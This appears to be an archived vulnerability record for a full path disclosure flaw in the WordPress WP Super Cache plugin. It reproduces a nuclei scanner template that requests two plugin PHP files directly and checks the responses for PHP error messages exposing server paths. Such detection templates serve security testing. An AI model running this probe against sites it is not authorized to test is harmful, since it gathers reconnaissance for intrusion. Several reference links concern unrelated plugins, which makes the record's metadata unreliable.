---
title: 'wp-super-cache-fpd: WordPress WP Super Cache - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress WP Super Cache
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-super-cache-fpd.yaml
biupoc_url: https://poc.biu.life/ti/f_t9QZNNUbX_SaKZMh4-xOTsyoGtme2x63Oc2lX4ND9SaBEsq_mXY5JfhImSeDpbVApHeLiyW69c59Vmf29Ns92GOp_GsY__1Lsij3zp2SirPtqYONE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
- https://wpscan.com/plugin/wp-super-cache/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-super-cache
- https://nvd.nist.gov/vuln/detail/CVE-2021-24209
- https://www.exploit-db.com/exploits/49718
- https://patchstack.com/database/wordpress/plugin/super-refer-a-friend/vulnerability/wordpress-super-refer-a-friend-plugin-full-path-disclosure
- https://s4e.io/tools/wordpress-events-manager-full-path-disclosure-detection-scanner
---

# wp-super-cache-fpd: WordPress WP Super Cache - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f_t9QZNNUbX_SaKZMh4-xOTsyoGtme2x63Oc2lX4ND9SaBEsq_mXY5JfhImSeDpbVApHeLiyW69c59Vmf29Ns92GOp_GsY__1Lsij3zp2SirPtqYONE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress WP Super Cache
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress WP Super Cache plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-super-cache-fpd

info:
  name: WordPress WP Super Cache - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress WP Super Cache plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/super-cache/
  metadata:
    max-request: 1
    verified: true
    publicwww-query: "/plugins/wp-super-cache/"
  tags: debug,wordpress,fpd,vuln,wp-super-cache,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wp-super-cache/ossdl-cdn.php"
      - "{{BaseURL}}/wp-content/plugins/wp-super-cache/rest/load.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "plugins/wp-super-cache")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4b0a00483046022100b7d9d45d2b59d745cf87ddd884a9482c6957a9b3eddb9a607d904dae03b2f039022100b099de84357eb7c51ef4d2bab872ea88c17df60d6b1bb8f78234c9fccbe20686:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-super-cache-fpd-wordpress-wp-super-cache-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-super-cache-fpd-wordpress-wp-super-cache-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-super-cache-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
- https://wpscan.com/plugin/wp-super-cache/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-super-cache
- https://nvd.nist.gov/vuln/detail/CVE-2021-24209
- https://www.exploit-db.com/exploits/49718
- https://patchstack.com/database/wordpress/plugin/super-refer-a-friend/vulnerability/wordpress-super-refer-a-friend-plugin-full-path-disclosure
- https://s4e.io/tools/wordpress-events-manager-full-path-disclosure-detection-scanner
